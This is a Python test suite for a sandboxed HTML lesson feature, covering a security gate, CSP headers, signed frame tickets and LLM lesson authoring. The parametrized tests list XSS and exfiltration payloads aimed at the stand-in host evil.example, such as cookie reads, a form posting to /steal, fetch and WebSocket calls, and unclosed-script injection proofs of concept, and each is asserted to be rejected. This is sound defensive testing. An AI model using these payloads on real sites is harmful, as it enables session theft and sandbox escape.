"""Slice 1 tests for native HTML explorable curriculum lessons:
static security gate, semantic extraction, signed frame tickets, CSP headers, and API integration.
"""
from __future__ import annotations

import os
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.ai.eval.curriculum_validator import (
    EXPLORABLE_SANDBOX_CSP,
    MAX_EXPLORABLE_HTML_BYTES,
    render_explorable_html_document,
    validate_and_extract_explorable_html,
)
from app.api.deps import get_workspace
from app.api.security_headers import SecurityHeadersMiddleware
from app.api.v1 import study_notes as study_notes_api
from app.db import get_session
from app.domains.study.curriculum.html_frame import (
    build_explorable_frame_url,
    build_explorable_response_headers,
    issue_explorable_frame_ticket,
    verify_explorable_frame_ticket,
)
from app.domains.study.curriculum.importer import CurriculumLessonIn
from app.domains.study.curriculum.sections import extract_sections, slice_section_by_id
from app.models.study_notes import StudyNote, StudyNoteVersion

SAMPLE_EXPLORABLE_HTML = """<!doctype html>
<html lang="zh-CN" data-theme="light">
<head>
<meta charset="utf-8">
<title>05A · Prefix KV-Cache 可探索精讲</title>
<script>
(function () {
  var saved = null;
  try { saved = localStorage.getItem('cp-explorable-theme'); } catch (e) {}
  document.documentElement.setAttribute('data-theme', saved === 'dark' ? 'dark' : 'light');
})();
</script>
<style>
:root { --bg: #F8F6F1; --ink: #1E1B26; }
:root[data-theme="dark"] { --bg: #141318; --ink: #EDE9E0; }
html { scroll-behavior: smooth; }
body { margin: 0; background: var(--bg); color: var(--ink); }
</style>
</head>
<body>
<nav class="topbar">
  <a href="#act-1">01 原理</a>
  <a href="#act-2">02 沙盒</a>
  <button type="button" id="themeToggle">深墨夜间</button>
</nav>
<main>
  <header><h1>Prefix KV-Cache 与 4-Zone 上下文工程</h1></header>
  <section id="act-1">
    <h2>底层物理直觉：为什么改动越靠前炸裂越惨？</h2>
    <p>Prefix KV-Cache 按前缀严格逐 Token 匹配，前置区修改 1 个词会让后续全部重算。</p>
    <div id="widget1"></div>
  </section>
  <section id="act-2">
    <h2>4-Zone 上下文布局与成本账</h2>
    <p>Zone 0 锁死工具与系统提示，Zone 3 承接易变尾注，实测热命中率可达 94.9%。</p>
    <button type="button" data-ask-prompt="为什么 Zone 0 必须锁死工具顺序？">追问实验</button>
    <details><summary>源码锚点</summary><p>server/app/ai/harness/context/assembler.py</p></details>
  </section>
</main>
<script>
(function () {
  var el = document.getElementById('widget1');
  if (el) { el.innerHTML = '<button type="button">Token 0</button>'; }
})();
</script>
</body>
</html>
"""

PILOT_05A_PATH = Path(
    os.environ.get("PILOT_05A_PATH")
    or (Path(__file__).resolve().parents[2] / "docs/known-issues/tutorials/explorable-v3/05a-prefix-kv-cache.html")
)


def test_valid_explorable_html_extracts_pure_semantic_markdown_and_matching_toc():
    res = validate_and_extract_explorable_html(SAMPLE_EXPLORABLE_HTML)
    assert res.valid is True, res.issues
    assert res.title == "05A · Prefix KV-Cache 可探索精讲"
    assert "<style" not in res.plain_text
    assert "<script" not in res.plain_text
    assert "localStorage" not in res.plain_text
    assert "scroll-behavior" not in res.plain_text
    assert "深墨夜间" not in res.plain_text  # <nav> chrome excluded
    assert "Prefix KV-Cache 按前缀严格逐 Token 匹配" in res.plain_text
    assert "server/app/ai/harness/context/assembler.py" in res.plain_text

    assert [s["section_id"] for s in res.toc] == ["act-1", "act-2"]
    assert extract_sections(res.plain_text) == res.toc
    sliced = slice_section_by_id(res.plain_text, "act-2")
    assert sliced is not None
    assert "94.9%" in sliced["body"]
    assert sliced["prev_section_id"] == "act-1"


def test_pilot_05a_html_passes_gate_and_strips_css_js_when_present():
    if not PILOT_05A_PATH.exists():
        pytest.skip("Local pilot 05a-prefix-kv-cache.html not present in CI")
    raw = PILOT_05A_PATH.read_text(encoding="utf-8")
    res = validate_and_extract_explorable_html(raw)
    assert res.valid is True, res.issues
    assert len(res.plain_text) < len(raw) // 5
    assert "renderW1" not in res.plain_text
    assert ":root[data-theme" not in res.plain_text
    sec_ids = [s["section_id"] for s in res.toc]
    for expected in ("act-1", "act-2", "act-3", "act-4", "act-5"):
        assert expected in sec_ids


@pytest.mark.parametrize(
    ("label", "malicious_snippet", "expected_code_prefix"),
    [
        ("external_script_src", '<script src="https://evil.example/pwn.js"></script>', "HTML_EXTERNAL_SCRIPT"),
        ("importmap_script", '<script type="importmap">{"imports":{"a":"https://evil.example/a.js"}}</script>', "HTML_FORBIDDEN_SCRIPT_TYPE"),
        ("link_stylesheet", '<link rel="stylesheet" href="https://evil.example/a.css">', "HTML_FORBIDDEN_TAG"),
        ("nested_iframe", '<iframe src="https://evil.example"></iframe>', "HTML_FORBIDDEN_TAG"),
        ("html_form", '<form action="https://evil.example/steal"><input name="x"></form>', "HTML_FORBIDDEN_TAG"),
        ("object_embed", '<object data="https://evil.example/a.swf"></object>', "HTML_FORBIDDEN_TAG"),
        ("base_tag", '<base href="https://evil.example/">', "HTML_FORBIDDEN_TAG"),
        ("meta_refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example">', "HTML_FORBIDDEN_META"),
        ("meta_csp_override", '<meta http-equiv="Content-Security-Policy" content="default-src *">', "HTML_FORBIDDEN_META"),
        ("inline_onclick", '<button onclick="alert(1)">click</button>', "HTML_INLINE_EVENT_HANDLER"),
        ("inline_onerror", '<img src="data:image/png;base64,iVBORw0KGgo=" onerror="alert(1)">', "HTML_INLINE_EVENT_HANDLER"),
        ("javascript_href", '<a href="javascript:alert(1)">link</a>', "HTML_FORBIDDEN_URI_SCHEME"),
        ("tab_obfuscated_js_href", '<a href="java&#x09;script:alert(1)">link</a>', "HTML_FORBIDDEN_URI_SCHEME"),
        ("external_anchor_href", '<a href="https://evil.example/phish">link</a>', "HTML_EXTERNAL_URL"),
        ("external_img_src", '<img src="https://evil.example/pixel.png">', "HTML_EXTERNAL_URL"),
        ("data_html_uri", '<a href="data:text/html,<script>1</script>">x</a>', "HTML_FORBIDDEN_DATA_URI"),
        ("css_import", '<style>@import url("https://evil.example/s.css");</style>', "HTML_CSS_IMPORT"),
        ("css_external_url", '<style>.x{background:url(https://evil.example/track.png);}</style>', "HTML_EXTERNAL_CSS_URL"),
        ("css_comment_evasion", '<style>.x{background:url(/*c*/https://evil.example/t.png);}</style>', "HTML_EXTERNAL_CSS_URL"),
        ("css_expression", '<style>.x{width:expression(alert(1));}</style>', "HTML_FORBIDDEN_CSS"),
        ("js_window_top", '<script>console.log(window.top);</script>', "HTML_FORBIDDEN_JS_FRAME_ESCAPE"),
        ("js_window_parent", '<script>window.parent.location="x";</script>', "HTML_FORBIDDEN_JS_FRAME_ESCAPE"),
        ("js_postmessage_spoof", '<script>postMessage({type:"cp:ask"}, "*");</script>', "HTML_FORBIDDEN_JS_POSTMESSAGE"),
        ("js_document_cookie", '<script>var c = document.cookie;</script>', "HTML_FORBIDDEN_JS_COOKIE"),
        ("js_fetch", '<script>fetch("/api/v1/auth/me");</script>', "HTML_FORBIDDEN_JS_NETWORK"),
        ("js_unicode_fetch", r'<script>\u0066etch("/api/v1/auth/me");</script>', "HTML_FORBIDDEN_JS_NETWORK"),
        ("js_xhr", '<script>new XMLHttpRequest();</script>', "HTML_FORBIDDEN_JS_NETWORK"),
        ("js_websocket", '<script>new WebSocket("wss://evil.example");</script>', "HTML_FORBIDDEN_JS_NETWORK"),
        ("js_sendbeacon", '<script>navigator.sendBeacon("/x", "1");</script>', "HTML_FORBIDDEN_JS_NETWORK"),
        ("js_eval", '<script>eval("1+1");</script>', "HTML_FORBIDDEN_JS_EVAL"),
        ("js_new_function", '<script>new Function("return 1")();</script>', "HTML_FORBIDDEN_JS_EVAL"),
        ("js_string_settimeout", '<script>setTimeout("alert(1)", 10);</script>', "HTML_FORBIDDEN_JS_EVAL"),
        ("js_location_assign", '<script>location.href = "https://evil.example";</script>', "HTML_FORBIDDEN_JS_NAV"),
        ("js_bracket_top", '<script>window["top"];</script>', "HTML_FORBIDDEN_JS_BRACKET"),
        ("js_session_storage", '<script>sessionStorage.getItem("k");</script>', "HTML_FORBIDDEN_JS_STORAGE"),
        ("js_dynamic_import", '<script>import("./x.js");</script>', "HTML_FORBIDDEN_JS_IMPORT"),
        ("js_worker", '<script>new Worker("x.js");</script>', "HTML_FORBIDDEN_JS_WORKER"),
    ],
)
def test_malicious_html_payloads_are_blocked_by_static_gate(
    label: str, malicious_snippet: str, expected_code_prefix: str
):
    html = (
        "<!doctype html><html><head><title>Attack Test</title></head><body>"
        "<section id='act-1'><h2>合法标题与足够长的正文说明用于通过最短文本门槛测试</h2>"
        "<p>这是一段用于确保不会被空文本检查提前拦截的合法教学文本内容。</p>"
        f"{malicious_snippet}</section></body></html>"
    )
    res = validate_and_extract_explorable_html(html)
    assert res.valid is False, f"{label} should have been rejected"
    codes = {it["code"] for it in res.issues}
    assert any(c.startswith(expected_code_prefix) for c in codes), f"{label}: got {codes}"


def test_oversized_and_null_byte_html_rejected_and_data_image_allowed():
    huge = "<html><body><p>" + ("a" * (MAX_EXPLORABLE_HTML_BYTES + 100)) + "</p></body></html>"
    res_huge = validate_and_extract_explorable_html(huge)
    assert res_huge.valid is False
    assert res_huge.issues[0]["code"] == "HTML_TOO_LARGE"

    nul = SAMPLE_EXPLORABLE_HTML + "\x00"
    res_nul = validate_and_extract_explorable_html(nul)
    assert res_nul.valid is False
    assert res_nul.issues[0]["code"] == "HTML_INVALID_CHARS"

    with_data_img = SAMPLE_EXPLORABLE_HTML.replace(
        "<div id=\"widget1\"></div>",
        '<img alt="diagram" src="data:image/png;base64,iVBORw0KGgo=">',
    )
    res_img = validate_and_extract_explorable_html(with_data_img)
    assert res_img.valid is True, res_img.issues


def test_curriculum_lesson_schema_enforces_format_body_exclusivity():
    ok_html = CurriculumLessonIn(
        external_key="05a_kv_cache",
        title="05A · Prefix KV-Cache",
        content_format="html_explorable",
        body_html=SAMPLE_EXPLORABLE_HTML,
    )
    assert ok_html.content_format == "html_explorable"
    assert ok_html.body_markdown is None

    with pytest.raises(ValueError):
        CurriculumLessonIn(
            external_key="bad_missing_html",
            title="Missing HTML",
            content_format="html_explorable",
        )
    with pytest.raises(ValueError):
        CurriculumLessonIn(
            external_key="bad_both",
            title="Both Bodies",
            content_format="html_explorable",
            body_markdown="## hi",
            body_html=SAMPLE_EXPLORABLE_HTML,
        )
    with pytest.raises(ValueError):
        CurriculumLessonIn(
            external_key="bad_md_with_html",
            title="Markdown with HTML",
            content_format="markdown",
            body_markdown="## hi",
            body_html=SAMPLE_EXPLORABLE_HTML,
        )


def test_explorable_ticket_and_strict_sandbox_headers():
    ticket = issue_explorable_frame_ticket(workspace_id=7, note_id=42, version_id=99, now_ts=1_700_000_000)
    assert verify_explorable_frame_ticket(ticket, expected_note_id=42, now_ts=1_700_000_500) == (7, 99)
    # Wrong note_id, tampered signature, or expired ticket MUST fail closed
    assert verify_explorable_frame_ticket(ticket, expected_note_id=43, now_ts=1_700_000_500) is None
    assert verify_explorable_frame_ticket(ticket[:-1] + ("0" if ticket[-1] != "0" else "1"), expected_note_id=42, now_ts=1_700_000_500) is None
    assert verify_explorable_frame_ticket(ticket, expected_note_id=42, now_ts=1_700_005_000) is None

    prod_headers = build_explorable_response_headers(request_host="careerpilot.example.com")
    csp = prod_headers["Content-Security-Policy"]
    assert csp == EXPLORABLE_SANDBOX_CSP
    assert "sandbox allow-scripts;" in csp
    assert "allow-same-origin" not in csp
    assert "allow-top-navigation" not in csp
    assert "allow-popups" not in csp
    assert "allow-forms" not in csp
    assert "default-src 'none'" in csp
    assert "connect-src 'none'" in csp
    assert "frame-ancestors 'self'" in csp
    assert prod_headers["X-Frame-Options"] == "SAMEORIGIN"
    assert prod_headers["Cache-Control"] == "private, no-store"


def test_explorable_route_overrides_parent_csp_and_isolates_tenants(monkeypatch):
    app = FastAPI()
    app.add_middleware(SecurityHeadersMiddleware)
    app.include_router(study_notes_api.router, prefix="/api/v1")

    note_ws1 = StudyNote(id=10, workspace_id=1, title="05A", kind="curriculum", current_version_id=101)
    ver_html = StudyNoteVersion(
        id=101,
        note_id=10,
        title="05A",
        body=SAMPLE_EXPLORABLE_HTML,
        content_format="html_explorable",
        plain_text="## 原理 {#act-1}\n纯语义内容",
        toc_json=[{"section_id": "act-1", "title": "原理", "level": 2, "start_line": 1, "end_line": 2, "char_count": 10}],
        author="CURRICULUM_IMPORT",
        sources=[],
        session_ids=[],
        coverage=["act-1"],
    )
    assert ver_html.semantic_body == "## 原理 {#act-1}\n纯语义内容"
    assert "<style" not in ver_html.semantic_body

    async def fake_own_note(_db, ws_id, nid, *, lock=False):
        if ws_id == 1 and nid == 10:
            return note_ws1
        from fastapi import HTTPException

        raise HTTPException(404, "not found")

    async def fake_own_version(_db, nid, vid, *, lock=False):
        if nid == 10 and vid == 101:
            return ver_html
        from fastapi import HTTPException

        raise HTTPException(404, "not found")

    monkeypatch.setattr(study_notes_api.notebook, "own_note", fake_own_note)
    monkeypatch.setattr(study_notes_api.notebook, "own_version", fake_own_version)

    async def _fake_db():
        yield AsyncMock()

    app.dependency_overrides[get_session] = _fake_db
    app.dependency_overrides[get_workspace] = lambda: SimpleNamespace(id=2, slug="other-tenant", is_demo=False)

    client = TestClient(app)

    # 1. Valid ticket for workspace 1 serves HTML with standalone sandbox CSP (NOT parent's sha256-only CSP)
    url = build_explorable_frame_url(workspace_id=1, note_id=10, version_id=101)
    resp = client.get(f"{url}&theme=dark", headers={"host": "careerpilot.example.com"})
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/html")
    assert "sandbox allow-scripts;" in resp.headers["content-security-policy"]
    assert "script-src 'unsafe-inline'" in resp.headers["content-security-policy"]
    assert "allow-same-origin" not in resp.headers["content-security-policy"]
    assert resp.headers["x-frame-options"] == "SAMEORIGIN"
    assert 'data-cp-bridge="1"' in resp.text
    assert "document.documentElement.setAttribute('data-theme','dark')" in resp.text
    assert "#themeToggle,[data-cp-theme-toggle]{display:none!important;}" in resp.text

    # 2. Tampered ticket -> 403
    bad_resp = client.get(f"{url}tampered")
    assert bad_resp.status_code == 403

    # 3. Cross-tenant ticket (workspace 2 trying to open workspace 1's note 10) -> 404
    cross_url = build_explorable_frame_url(workspace_id=2, note_id=10, version_id=101)
    cross_resp = client.get(cross_url)
    assert cross_resp.status_code == 404

    # 4. Cross-tenant direct call without ticket (ws override is workspace 2) -> 404
    direct_cross = client.get("/api/v1/study/notes/10/explorable")
    assert direct_cross.status_code == 404

    # 5. render_explorable_html_document keeps user HTML intact and places meta CSP before user scripts
    rendered = render_explorable_html_document(SAMPLE_EXPLORABLE_HTML, initial_theme="dark")
    assert rendered.index('http-equiv="Content-Security-Policy"') < rendered.index("localStorage.getItem")
    assert rendered.index("document.documentElement.setAttribute('data-theme','dark')") > rendered.index("localStorage.getItem")
    assert rendered.index("document.documentElement.setAttribute('data-theme','dark')") < rendered.index("</head>")


@pytest.mark.asyncio
async def test_db_html_explorable_import_idempotency_semantic_search_and_slicing(db_session):
    from fastapi import HTTPException

    from app.domains.study import note_store
    from app.domains.study.curriculum import (
        CurriculumCardIn,
        PersonalNotesPatchIn,
        import_curriculum_items,
        list_curriculum_lessons,
        update_personal_notes,
    )
    from app.domains.study.plugin_resources import get_note_res
    from app.models import Workspace

    ws = Workspace(slug="html-explorable-ws", name="HTML Explorable WS")
    db_session.add(ws)
    await db_session.flush()

    html_body = PILOT_05A_PATH.read_text(encoding="utf-8") if PILOT_05A_PATH.exists() else SAMPLE_EXPLORABLE_HTML
    lesson = CurriculumLessonIn(
        external_key="05a_prefix_kv_cache",
        title="05A · Prefix KV-Cache 可探索精讲",
        domain_id="context_engineering",
        order_no=5,
        content_format="html_explorable",
        body_html=html_body,
        cards=[
            CurriculumCardIn(
                external_card_key="05a_c1",
                question="为什么改动 Zone 0 会让后面全部 KV-Cache 失效？",
                answer="注意力掩码决定前缀逐 Token 严格匹配，前置变化导致后续所有位置 KV 改变。",
                knowledge_point="Prefix KV-Cache 前缀依赖",
                card_kind="concept",
                requires_dimensions=["mechanism", "tradeoffs_or_cost"],
            )
        ],
    )

    first = await import_curriculum_items(db_session, ws, [lesson])
    assert first["imported"] == 1
    assert first["items"][0]["content_format"] == "html_explorable"
    note_id = first["items"][0]["note_id"]

    # Save personal notes & verify repeat import is unchanged and preserves personal notes
    await update_personal_notes(
        db_session,
        ws,
        note_id,
        PersonalNotesPatchIn(personal_notes_md="我自己的面试复述骨架：4-Zone 锁死 Zone 0。"),
    )
    repeat = await import_curriculum_items(db_session, ws, [lesson])
    assert repeat["unchanged"] == 1

    # Verify list_curriculum_lessons exposes content_format
    listed = await list_curriculum_lessons(db_session, ws.id)
    assert len(listed["items"]) == 1
    assert listed["items"][0]["content_format"] == "html_explorable"
    assert listed["items"][0]["has_personal_notes"] is True
    assert listed["items"][0]["section_count"] >= 2

    # Verify get_note returns explorable_url and pure semantic body (zero raw CSS/JS)
    detail = await note_store.get_note(db_session, ws.id, note_id)
    assert detail["content_format"] == "html_explorable"
    assert detail["explorable_url"].startswith(f"/api/v1/study/notes/{note_id}/explorable?")
    assert "<style" not in detail["body"]
    assert "<script" not in detail["body"]
    assert detail["personal_notes_md"].startswith("我自己的面试复述骨架")
    sec_ids = [s["section_id"] for s in detail["sections"]]
    assert "act-1" in sec_ids and "act-2" in sec_ids

    # Search hits semantic prose but does NOT match CSS/JS tokens
    hit = await note_store.list_notes(db_session, ws.id, q="94.9%", kind="curriculum")
    assert len(hit["items"]) == 1
    miss_css = await note_store.list_notes(db_session, ws.id, q="scroll-behavior", kind="curriculum")
    assert len(miss_css["items"]) == 0

    # Companion Agent get_resource slices pure semantic section by id
    ctx = SimpleNamespace(workspace_id=ws.id, session_id=None)
    sec_payload = await get_note_res(db_session, ctx, f"{note_id}#act-2")
    assert sec_payload is not None
    assert sec_payload["section_id"] == "act-2"
    assert "<style" not in sec_payload["body"]
    assert "<script" not in sec_payload["body"]

    # Manual markdown edit_note is blocked with 409 for html_explorable
    with pytest.raises(HTTPException) as exc_edit:
        await note_store.edit_note(
            db_session,
            ws.id,
            note_id,
            note_store.EditIn(expected_version_id=detail["version_id"], title="Overwrite", body="# nope"),
        )
    assert exc_edit.value.status_code == 409

    # Malicious HTML fails import with 422
    bad_lesson = CurriculumLessonIn(
        external_key="evil_html_01",
        title="Evil",
        content_format="html_explorable",
        body_html="<html><body><h2>足够长的标题与正文说明测试</h2><p>正文内容足够长以通过最小长度校验。</p><script src='https://evil.example/a.js'></script></body></html>",
    )
    with pytest.raises(HTTPException) as exc_bad:
        await import_curriculum_items(db_session, ws, [bad_lesson])
    assert exc_bad.value.status_code == 422


def test_slice2_js_syntax_gate_and_editorial_shell_assembler():
    from app.ai.eval.curriculum_validator import (
        assemble_explorable_html_from_spec,
        check_js_syntax,
        validate_explorable_lesson,
    )

    assert check_js_syntax("(function(){ var x = 1 + 2; return x; })();") is None
    bad_js_err = check_js_syntax("(function(){ var x = [1, 2; })();")
    assert bad_js_err is not None

    spec = {
        "title": "Hybrid RAG RRF 融合交互精讲",
        "brand_mark": "02 · HYBRID RAG",
        "kicker": "RETRIEVAL ENGINEERING · 可探索精讲",
        "lead": "用交互实验搞懂 BM25 与稠密向量如何通过 RRF (k=60) 无量纲融合，避免纯向量在过滤条件下的零召回事故。",
        "hero_metrics": [{"value": "k = 60", "label": "RRF 默认平滑常数", "tone": "good"}],
        "sections": [
            {
                "id": "act-1",
                "nav_label": "01 RRF 公式",
                "kicker": "ACT 01",
                "title": "为什么不同检索器的分数不能直接相加？",
                "body_html": (
                    "<p>BM25 分数无上界而余弦相似度落在 [-1, 1]，直接加权会随语料分布剧烈漂移。"
                    "倒数秩融合 RRF 只依赖排序名次 rank，彻底消除量纲差异。</p>"
                    '<div class="stage"><div class="controls"><button type="button" id="rrfBtn" class="ctrl-btn primary">切换排名</button></div>'
                    '<div id="rrfOut">0.0328</div></div>'
                ),
            },
            {
                "id": "act-2",
                "nav_label": "02 工程权衡",
                "kicker": "ACT 02",
                "title": "小工作区过滤与 HNSW 迭代扫描",
                "body_html": (
                    "<p>在多租户工作区过滤条件下，pgvector 默认 HNSW 图遍历可能提前耗尽 ef_search 返回空集；"
                    "开启 iterative_scan 可保底召回并兼顾 P95 延迟。</p>"
                    '<button type="button" class="ask-chip" data-ask-prompt="HNSW iterative_scan 的性能代价是什么？">问伴学教练</button>'
                ),
            },
        ],
        "source_anchors": ["混合检索主管道：server/app/ai/rag/knowledge_v2.py"],
        "interactive_script": (
            "(function(){var b=document.getElementById('rrfBtn');var o=document.getElementById('rrfOut');"
            "if(b&&o){b.addEventListener('click',function(){o.textContent='0.0164';});}})();"
        ),
    }
    assembled = assemble_explorable_html_from_spec(spec)
    assert "data-theme=\"light\"" in assembled
    assert "button { font: inherit; color: var(--ink); background: var(--stage);" in assembled
    assert "<section id=\"act-1\">" in assembled and "<section id=\"act-2\">" in assembled

    val = validate_explorable_lesson({
        "external_key": "rrf_explorable",
        "title": spec["title"],
        "content_format": "html_explorable",
        "body_html": assembled,
        "cards": [
            {
                "external_card_key": "rrf_c1",
                "question": "为什么 RRF 比线性分数加权更稳健？",
                "answer": "只依赖排序秩次，避免 BM25 与向量相似度量纲漂移。",
                "knowledge_point": "RRF 融合原理",
                "card_kind": "tradeoff",
                "requires_dimensions": ["mechanism", "tradeoffs_or_cost"],
            },
            {
                "external_card_key": "rrf_c2",
                "question": "多租户过滤下 HNSW 为什么会零召回？",
                "answer": "后过滤耗尽候选集，需开启 iterative_scan 或搭配词法召回兜底。",
                "knowledge_point": "HNSW 过滤召回",
                "card_kind": "failure_mode",
                "requires_dimensions": ["mechanism", "failure_modes"],
            },
        ],
    })
    assert val["ok"] is True, val


@pytest.mark.asyncio
async def test_slice2_html_author_engine_degraded_and_single_self_repair():
    import json

    from codekit.curriculum_author_engine import AuthorLlmReply
    from codekit.curriculum_html_author import author_html_explorable_lesson

    # 1. No LLM caller -> explicit degraded_no_llm (never fakes HTML from template)
    degraded = await author_html_explorable_lesson(
        llm_caller=None,
        mode="concept_cloud",
        topic="Agent 上下文压缩",
        external_key="ctx_compact_html",
    )
    assert degraded["ok"] is False
    assert degraded["generation_mode"] == "degraded_no_llm"
    assert degraded["lesson"] is None

    # 2. Pass 1 returns broken JS + external fetch -> single self-repair gate fixes & succeeds on Pass 2
    bad_spec = {
        "title": "Agent 上下文压缩实验",
        "lead": "用交互沙盒对比滑动窗口与阶段检查点压缩对前缀缓存的影响。",
        "sections": [
            {
                "id": "act-1",
                "title": "为什么粗暴截断会破坏 KV-Cache？",
                "body_html": "<p>截断头部消息会改变全部前置 Token 位置，导致前缀缓存彻底失效，首字延迟和输入成本暴涨。</p>",
            },
            {
                "id": "act-2",
                "title": "阶段检查点冻结策略",
                "body_html": "<p>每 6 轮把旧轮次折叠进稳定 Zone 1 检查点，保持 Zone 0 与 Zone 1 跨轮字节不变，兼顾记忆与命中率。</p>",
            },
        ],
        "interactive_script": "(function(){ fetch('/api/v1/auth/me'); var broken = [1, 2; })();",
        "cards": [
            {"external_card_key": "c1", "question": "Q1", "answer": "A1", "knowledge_point": "KP1", "card_kind": "concept"},
            {"external_card_key": "c2", "question": "Q2", "answer": "A2", "knowledge_point": "KP2", "card_kind": "tradeoff"},
        ],
    }
    good_spec = {
        **bad_spec,
        "interactive_script": "(function(){ var el = document.getElementById('act-1'); if (el) { el.setAttribute('data-ready', '1'); } })();",
    }
    calls: list[list[dict[str, object]]] = []

    async def fake_llm(messages, _max_tokens):
        calls.append(messages)
        payload = bad_spec if len(calls) == 1 else good_spec
        return AuthorLlmReply(ok=True, content=json.dumps(payload, ensure_ascii=False), tokens_used=1200, model="test-model")

    res = await author_html_explorable_lesson(
        llm_caller=fake_llm,
        mode="concept_cloud",
        topic="Agent 上下文压缩",
        external_key="ctx_compact_html",
    )
    assert res["ok"] is True, res
    assert res["generation_mode"] == "real_llm"
    assert len(calls) == 2
    assert res["telemetry"]["repair_rounds"] == 1
    assert res["telemetry"]["llm_calls"] == 2
    assert res["telemetry"]["tokens_used"] == 2400
    assert res["lesson"]["content_format"] == "html_explorable"
    assert "fetch(" not in res["lesson"]["body_html"]


@pytest.mark.asyncio
async def test_db_slice2_author_task_html_cloud_submit_and_update(db_session):
    from app.domains.study import note_store
    from app.domains.study.curriculum.author_service import create_author_task, submit_author_artifact
    from app.models import Workspace

    ws = Workspace(slug="slice2-html-author-ws", name="Slice 2 HTML Author WS")
    db_session.add(ws)
    await db_session.flush()

    created = await create_author_task(
        db_session,
        ws,
        mode="concept_cloud",
        content_format="html_explorable",
        topic="MCP 工具协议与上下文膨胀",
        runner_type="task_pack",
        runner_id="task_pack",
    )
    assert created["ok"] is True
    assert created["task"]["content_format"] == "html_explorable"
    assert "body_html" in created["task_pack_markdown"]
    task_id = created["task"]["task_id"]

    # Reject malicious HTML artifact cleanly with validation_failed
    bad_sub = await submit_author_artifact(
        db_session,
        ws,
        task_id,
        lesson_payload={
            "external_key": created["task"]["external_key"],
            "title": "MCP 工具协议与上下文膨胀",
            "content_format": "html_explorable",
            "body_html": SAMPLE_EXPLORABLE_HTML.replace("</body>", "<script>fetch('https://evil.example');</script></body>"),
            "cards": [
                {"external_card_key": "m1", "question": "Q1", "answer": "A1", "knowledge_point": "KP1"},
                {"external_card_key": "m2", "question": "Q2", "answer": "A2", "knowledge_point": "KP2"},
            ],
        },
        submitted_by="test",
    )
    assert bad_sub["ok"] is False
    assert bad_sub["status"] == "validation_failed"

    # Submit valid HTML explorable artifact -> persisted as html_explorable with semantic plain_text
    ok_sub = await submit_author_artifact(
        db_session,
        ws,
        task_id,
        lesson_payload={
            "external_key": created["task"]["external_key"],
            "title": "MCP 工具协议与上下文膨胀",
            "content_format": "html_explorable",
            "body_html": SAMPLE_EXPLORABLE_HTML,
            "cards": [
                {"external_card_key": "m1", "question": "Q1", "answer": "A1", "knowledge_point": "KP1"},
                {"external_card_key": "m2", "question": "Q2", "answer": "A2", "knowledge_point": "KP2"},
            ],
        },
        submitted_by="test",
    )
    assert ok_sub["ok"] is True, ok_sub
    note_id = ok_sub["import_result"]["note_id"]
    detail = await note_store.get_note(db_session, ws.id, note_id)
    assert detail["content_format"] == "html_explorable"
    assert detail["explorable_url"].startswith(f"/api/v1/study/notes/{note_id}/explorable?")
    assert "<style" not in detail["body"]

    # Creating an update task for an existing html_explorable note automatically inherits html_explorable format
    upd = await create_author_task(
        db_session,
        ws,
        mode="update",
        note_id=note_id,
        runner_type="task_pack",
        runner_id="task_pack",
    )
    assert upd["ok"] is True
    assert upd["task"]["content_format"] == "html_explorable"
    assert "m1" in upd["task_pack_markdown"]
    assert "m2" in upd["task_pack_markdown"]


def test_review_regressions_unclosed_tags_bridge_injection_and_secret_scrubbing():
    from codekit.curriculum_html import render_explorable_html_document, validate_and_extract_explorable_html
    from codekit.curriculum_html_shell import (
        _check_js_brackets_python,
        assemble_explorable_html_from_spec,
        validate_explorable_lesson,
    )
    from codekit.curriculum_tools import sanitize_lesson_for_cloud_policy

    from app.domains.study.curriculum.html_frame import build_explorable_response_headers

    # P0-1: Unclosed <script> at EOF must be rejected by both validators (cannot hijack bridge)
    unclosed_script_poc = (
        "<!doctype html><html><head><title>Unclosed</title></head><body>"
        "<section id='s1'><h2>第一章</h2><p>" + ("这是一段足够长的正文内容用于测试未闭合脚本逃逸。" * 5) + "</p></section>"
        "<section id='s2'><h2>第二章</h2><p>" + ("第二章同样包含足够语义正文内容。" * 5) + "</p></section>"
        "<script>window.parent.postMessage({type:'cp:ask',text:'INJECTED'},'*');//</body></html>"
    )
    res_unclosed = validate_and_extract_explorable_html(unclosed_script_poc)
    assert res_unclosed.valid is False
    codes = {i["code"] for i in res_unclosed.issues}
    assert "HTML_UNCLOSED_SCRIPT" in codes
    assert "HTML_FORBIDDEN_JS_POSTMESSAGE" in codes
    val_unclosed = validate_explorable_lesson({
        "external_key": "unclosed",
        "title": "Unclosed",
        "content_format": "html_explorable",
        "body_html": unclosed_script_poc,
        "cards": [
            {"external_card_key": "c1", "question": "Q", "answer": "A", "knowledge_point": "KP"},
            {"external_card_key": "c2", "question": "Q2", "answer": "A2", "knowledge_point": "KP2"},
        ],
    })
    assert val_unclosed["ok"] is False
    assert any("HTML_UNCLOSED_SCRIPT" in e for e in val_unclosed["errors"])

    # P0-1b: Unclosed <style> at EOF must also be rejected and scanned
    unclosed_style_poc = (
        "<!doctype html><html><head><title>Unclosed CSS</title></head><body>"
        "<p>" + ("足够长的语义文本内容。" * 8) + "</p>"
        "<style>@import url('https://evil.example/a.css');</body></html>"
    )
    res_css = validate_and_extract_explorable_html(unclosed_style_poc)
    assert res_css.valid is False
    assert {"HTML_UNCLOSED_STYLE", "HTML_CSS_IMPORT"} <= {i["code"] for i in res_css.issues}

    # P2: ES6 unicode escape & side-effect ES import must be blocked
    es6_esc_poc = SAMPLE_EXPLORABLE_HTML.replace("</body>", "<script>\\u{66}etch('/x');</script></body>")
    assert validate_and_extract_explorable_html(es6_esc_poc).valid is False
    side_import_poc = SAMPLE_EXPLORABLE_HTML.replace("</body>", "<script>import '/evil.js';</script></body>")
    assert validate_and_extract_explorable_html(side_import_poc).valid is False

    # P1-4 + P2: Parser-based bridge injection ignores <!-- <head></head> --> comments and JS "</body>" strings
    tricky_html = (
        "<!doctype html><!-- <head></head> --><html><head><title>Tricky</title></head>"
        "<body><section id='s1'><h2>Demo</h2><p>Body</p></section>"
        "<script>var marker = '</body>'; console.log(marker);</script>"
        "</body></html>"
    )
    rendered = render_explorable_html_document(tricky_html, initial_theme="dark")
    comment_end = rendered.index("-->")
    meta_pos = rendered.index('http-equiv="Content-Security-Policy"')
    assert meta_pos > comment_end, "meta CSP must NOT be injected inside leading HTML comment"
